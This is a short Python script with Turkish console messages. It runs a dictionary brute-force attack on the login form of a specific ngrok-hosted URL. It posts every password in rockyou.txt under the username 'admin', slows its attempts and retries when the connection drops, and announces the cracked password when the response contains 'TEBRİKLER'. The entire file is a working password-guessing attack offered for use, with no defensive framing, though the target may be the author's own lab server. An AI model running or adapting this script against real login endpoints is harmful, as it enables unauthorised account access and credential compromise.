import requests
from colorama import Fore, init
import time

init(autoreset=True)


TARGET_URL = "https://drying-mellifluent-oleta.ngrok-free.dev/login"
USERNAME = "admin"
WORDLIST = "rockyou.txt"

def attack():
    print(Fore.CYAN + "=== SALDIRI BAŞLATILIYOR (Ngrok Modu) ===")
    print(f"[*] Hedef: {TARGET_URL}")
    
    sayac = 0
    
    try:
        with open(WORDLIST, "r", encoding="latin-1", errors="ignore") as file:
            for line in file:
                password = line.strip()
                sayac += 1
                
               
                time.sleep(0.5) 
               

                if sayac % 10 == 0: # Her 10 denemede bir ekrana yaz
                    print(f"{Fore.BLUE}[*] {sayac}. şifre deneniyor... ({password})")

                data = {
                    "username": USERNAME,
                    "password": password
                }
                
                try:
                    response = requests.post(TARGET_URL, data=data)
                    
                    if response.status_code == 200 and "TEBRİKLER" in response.text:
                        print(f"\n{Fore.GREEN}[+]  ŞİFRE KIRILDI: {password}")
                        break 
                    
                except requests.exceptions.ConnectionError:
                
                    print(Fore.RED + f"[!] Bağlantı koptu, tekrar deneniyor... ({password})")
                    time.sleep(2) # Hata alınca 2 saniye dinlensin

    except FileNotFoundError:
        print("Wordlist bulunamadı!")

if __name__ == "__main__":
    attack()